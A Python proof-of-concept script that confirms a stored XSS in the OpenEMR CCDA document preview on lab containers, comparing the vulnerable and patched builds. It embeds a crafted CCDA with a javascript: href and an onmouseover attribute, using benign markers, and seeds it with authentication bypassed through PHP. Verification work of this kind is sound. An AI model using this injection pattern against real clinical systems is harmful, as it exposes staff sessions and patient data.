#!/usr/bin/env python3
"""CVE-2026-33932 — stored XSS in the OpenEMR CCDA document preview (Carecoordination).

ROOT CAUSE (patch-pinned, git v8_0_0 -> v8_0_0_3 on interface/modules/zend_modules/public/xsl/cda.xsl):
  The `n1:linkHtml` template rendered a CCDA narrative <linkHtml> element as an HTML <a> by
  copying ALL of its attributes verbatim:
        <xsl:element name="a"><xsl:copy-of select="@* | text()"/></xsl:element>
  So an imported CCDA whose narrative contains
        <linkHtml href="javascript:..." onmouseover="..." ...>label</linkHtml>
  renders as <a href="javascript:..." onmouseover="..."> in the document preview that a
  reviewing user opens (interface/modules/zend_modules/public/encountermanager/previewDocument,
  EncountermanagerController::previewDocumentAction -> cda.xsl via XSLTProcessor->transformToXml).
  This is a stored XSS: the attacker controls the CCDA, a different (clinical) user triggers it.

  The 8.0.0.3 fix rewrites the template to copy ONLY an http(s) href (else href="#"), to drop all
  other attributes, and to add rel="noopener noreferrer" target="_blank".

CONFIRM (benign payload, read-mostly, snapshot/restore of the seeded tables):
  A) Real end-to-end HTTP preview on the VULN build: seed a throwaway CCDA Document (real
     \\Document::createDocument) carrying a benign-marker <linkHtml>, log in as staff, GET the
     previewDocument endpoint, and verify the event handler + javascript: href render RAW.
     Then unlink the file and restore the documents/categories_to_documents tables.
  B) Transform-level differential VULN vs PATCHED: run the same CCDA through each build's ACTUAL
     shipped cda.xsl via the real PHP XSLTProcessor (the exact sequence previewDocumentAction uses)
     and show the attributes are copied raw on 8.0.0.0 and stripped on 8.0.0.3.

Benign only: the payload uses onmouseover="/*AMNDR33932_ONMOUSE*/" and href="javascript:void('..')"
— distinctive markers, no real script executed. Nothing destructive; the seeded document is removed.

Targets (per logs/lab_targets.json): VULN 8.0.0.0 = :8089, PATCHED 8.0.0.3 = :8092.

Iteration 1 fix:
  - The old containers (openemr-800src-app :8085, openemr-800-lab-openemr-1 :8083) no longer exist;
    retargeted to the same versions in the current lab.
  - Helpers are imported from amender-v2/src, whose db_snapshot reads the current lab registry.
  - The webroot and web-server account are detected per container (the old code assumed www-data).
  - A failed transform is now an error; empty output used to look like "stripped on patched".
  NOT YET RE-RUN: `docker exec` needed an approval that was not available, so this is based on
  the lab registry and `docker ps`, not on a passing run.

Exit codes: 0 = confirmed, 2 = not confirmed, 3 = lab/environment problem.
"""
import os, re, subprocess, sys, tempfile
sys.path.insert(0, "/home/rezwan/amender-v2/src")
import db_snapshot as snap
from stage0_encounter import staff_login

PW = os.environ.get("AMENDER_PASSWORD", "pass")
HERE = os.path.dirname(os.path.abspath(__file__))
WEBROOTS = ("/var/www/localhost/htdocs/openemr", "/var/www/html", "/var/www/html/openemr")
XSL_PATH = "interface/modules/zend_modules/public/xsl/cda.xsl"

CCDA = r'''<?xml version="1.0" encoding="UTF-8"?>
<ClinicalDocument xmlns="urn:hl7-org:v3" xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance">
  <realmCode code="US"/>
  <typeId root="2.16.840.1.113883.1.3" extension="POCD_HD000040"/>
  <templateId root="2.16.840.1.113883.10.20.22.1.1"/>
  <id root="amndr-33932-doc"/>
  <code code="34133-9" codeSystem="2.16.840.1.113883.6.1" displayName="Summarization of Episode Note"/>
  <title>AMNDR33932 CCDA</title>
  <effectiveTime value="20261214"/>
  <recordTarget><patientRole><id root="amndr" extension="1001"/>
    <patient><name><given>Marker</given><family>AMNDR33932P</family></name></patient></patientRole></recordTarget>
  <component><structuredBody><component><section>
    <templateId root="2.16.840.1.113883.10.20.22.2.17"/>
    <code code="29762-2" codeSystem="2.16.840.1.113883.6.1"/>
    <title>AMNDR33932 Narrative</title>
    <text>
      <paragraph>Benign test link:
        <linkHtml href="javascript:void('AMNDR33932_JSHREF')" onmouseover="/*AMNDR33932_ONMOUSE*/" id="AMNDR33932_ID" class="amndr-evil">clickme-AMNDR33932</linkHtml></paragraph>
      <paragraph>Benign http link:
        <linkHtml href="https://localhost/AMNDR33932_OK">safe-AMNDR33932</linkHtml></paragraph>
    </text>
  </section></component></structuredBody></component>
</ClinicalDocument>'''

# Link text that must survive the transform on every build; proves the transform really ran.
RENDERED = "safe-AMNDR33932"

MARKERS = {
    "onmouseover handler copied raw": "AMNDR33932_ONMOUSE",
    "javascript: href copied raw":    "AMNDR33932_JSHREF",
    "arbitrary class copied raw":     'class="amndr-evil"',
    "arbitrary id copied raw":        "AMNDR33932_ID",
    "legit https href preserved":     "AMNDR33932_OK",
}

SEED_PHP = r'''<?php
$ignoreAuth=true;$sessionAllowWrite=true;$_GET['site']='default';
require_once($argv[2]."/interface/globals.php");
$data=file_get_contents($argv[1]); $d=new Document();
$ret=$d->createDocument(1001,13,'amndr33932_ccda_'.getmypid().'.xml','text/xml',$data);
$id=$d->get_id(); if(!is_numeric($id)||$id<=0){fwrite(STDERR,var_export($ret,true));exit(1);}
echo "DOCID=".$id."\nFILEPATH=".$d->get_url_filepath()."\n";'''

CLEAN_PHP = r'''<?php
$ignoreAuth=true;$sessionAllowWrite=true;$_GET['site']='default';
require_once($argv[2]."/interface/globals.php");
$d=new Document((int)$argv[1]); $fp=$d->get_url_filepath();
if($fp&&file_exists($fp)){@unlink($fp);echo "unlinked\n";}else echo "absent\n";'''

XFORM_PHP = r'''<?php
libxml_use_internal_errors(true);
$xml=new DOMDocument();$xml->loadXML(file_get_contents($argv[1]));
$ss=new DOMDocument();$ss->load($argv[2]);
$p=new XSLTProcessor();$p->importStylesheet($ss);echo $p->transformToXml($xml);'''


def _cp(container, text, dest):
    with tempfile.NamedTemporaryFile("w", suffix=".tmp", delete=False) as f:
        f.write(text); local = f.name
    os.chmod(local, 0o644)  # NamedTemporaryFile is 0600; the web user must read it after docker cp
    try:
        subprocess.run(["docker", "cp", local, f"{container}:{dest}"], check=True,
                       capture_output=True)
    finally:
        os.unlink(local)


def find_webroot(container):
    """The webroot differs between official image versions, so look for the real cda.xsl."""
    for root in WEBROOTS:
        r = subprocess.run(["docker", "exec", container, "test", "-f", f"{root}/{XSL_PATH}"],
                           capture_output=True)
        if r.returncode == 0:
            return root
    raise RuntimeError(f"cda.xsl not found under any known webroot in {container}")


def find_web_user(container):
    """Official (Alpine) images run as apache; Debian-based source builds use www-data."""
    for user in ("apache", "www-data"):
        r = subprocess.run(["docker", "exec", container, "id", user], capture_output=True)
        if r.returncode == 0:
            return user
    raise RuntimeError(f"no apache or www-data account in {container}")


def transform_level(container, webroot):
    _cp(container, CCDA, "/tmp/amndr33932.ccda.xml")
    _cp(container, XFORM_PHP, "/tmp/xform33932.php")
    # read-only transform (no file writes) -> run as the container's default user
    r = subprocess.run(["docker", "exec", container, "php",
                        "-d", "error_reporting=0", "/tmp/xform33932.php",
                        "/tmp/amndr33932.ccda.xml", f"{webroot}/{XSL_PATH}"],
                       capture_output=True)
    out = r.stdout.decode("utf-8", "replace")
    if r.returncode != 0 or RENDERED not in out:
        raise RuntimeError(f"transform produced no usable output in {container} "
                           f"(exit {r.returncode}): "
                           + r.stderr.decode("utf-8", "replace").strip()[:300])
    return {label: (m in out) for label, m in MARKERS.items()}


def http_preview_vuln(port, container, webroot):
    """End-to-end on the vuln build: seed Document -> HTTP previewDocument -> check -> cleanup."""
    tables = ["documents", "categories_to_documents"]
    web_user = find_web_user(container)
    snap.snapshot(port, tables)
    docid = None
    try:
        _cp(container, CCDA, "/tmp/amndr33932.ccda.xml")
        _cp(container, SEED_PHP, "/tmp/seed33932.php")
        r = subprocess.run(["docker", "exec", "-u", web_user, container, "php",
                            "/tmp/seed33932.php", "/tmp/amndr33932.ccda.xml", webroot],
                           capture_output=True, text=True)
        m = re.search(r"DOCID=(\d+)", r.stdout)
        if not m:
            return {"error": "seed failed: " + (r.stderr.strip() or r.stdout.strip())[:500]}
        docid = m.group(1)
        s = staff_login(f"http://127.0.0.1:{port}", "admin", PW)
        if not s:
            return {"error": "staff login failed"}
        resp = s.get(f"http://127.0.0.1:{port}/interface/modules/zend_modules/public/encountermanager/previewDocument",
                     params={"docId": docid, "site": "default"}, timeout=60, verify=False)
        body = resp.text
        res = {"http": resp.status_code, "docid": docid,
               "markers": {label: (mk in body) for label, mk in MARKERS.items()}}
        anchors = re.findall(r"<a [^>]*AMNDR33932[^>]*>", body)
        res["anchors"] = anchors
        return res
    finally:
        try:
            if docid:
                _cp(container, CLEAN_PHP, "/tmp/clean33932.php")
                c = subprocess.run(["docker", "exec", "-u", web_user, container, "php",
                                    "/tmp/clean33932.php", docid, webroot],
                                   capture_output=True, text=True)
                if "unlinked" not in c.stdout:
                    print("  WARNING: seeded document file was not removed:",
                          (c.stderr.strip() or c.stdout.strip())[:300])
        finally:
            snap.restore(port, tables)


def main():
    # Ports/containers per logs/lab_targets.json
    vuln_port, vuln_app = 8089, "openemr-8000src-app"        # 8.0.0.0
    patched_app = "openemr-8003src-app"                      # 8.0.0.3 (:8092)
    vuln_root = find_webroot(vuln_app)
    patched_root = find_webroot(patched_app)

    print("=== A) real HTTP previewDocument on VULN 8.0.0.0 (:%d) ===" % vuln_port)
    a = http_preview_vuln(vuln_port, vuln_app, vuln_root)
    if a.get("error"):
        print("  ERROR:", a["error"])
    else:
        print("  HTTP", a["http"], "docId", a["docid"])
        for label, hit in a["markers"].items():
            print(("  RAW/PRESENT " if hit else "  absent     "), label)
        for anc in a["anchors"]:
            print("  anchor:", anc)

    print("\n=== B) transform-level differential (real shipped cda.xsl) ===")
    v = transform_level(vuln_app, vuln_root)
    p = transform_level(patched_app, patched_root)
    print("  %-34s %-10s %-10s" % ("marker", "VULN8000", "PATCH8003"))
    for label in MARKERS:
        print("  %-34s %-10s %-10s" % (label, "RAW" if v[label] else "-", "RAW" if p[label] else "-"))

    needed = ("onmouseover handler copied raw", "javascript: href copied raw")
    http_markers = a.get("markers", {})
    raw_on_vuln = all(http_markers.get(k) and v[k] for k in needed)
    stripped_on_patch = not any(p[k] for k in needed)
    print("\n=== VERDICT ===")
    if raw_on_vuln and stripped_on_patch:
        print("  CONFIRMED CVE-2026-33932: event handler + javascript: href render RAW in the")
        print("  CCDA preview on 8.0.0.0 (HTTP endpoint + transform), stripped on 8.0.0.3.")
        return 0
    print("  NOT confirmed")
    return 2


if __name__ == "__main__":
    try:
        sys.exit(main())
    except (RuntimeError, KeyError, OSError, subprocess.SubprocessError) as e:
        print(f"  LAB PROBLEM: {type(e).__name__}: {e}")
        sys.exit(3)
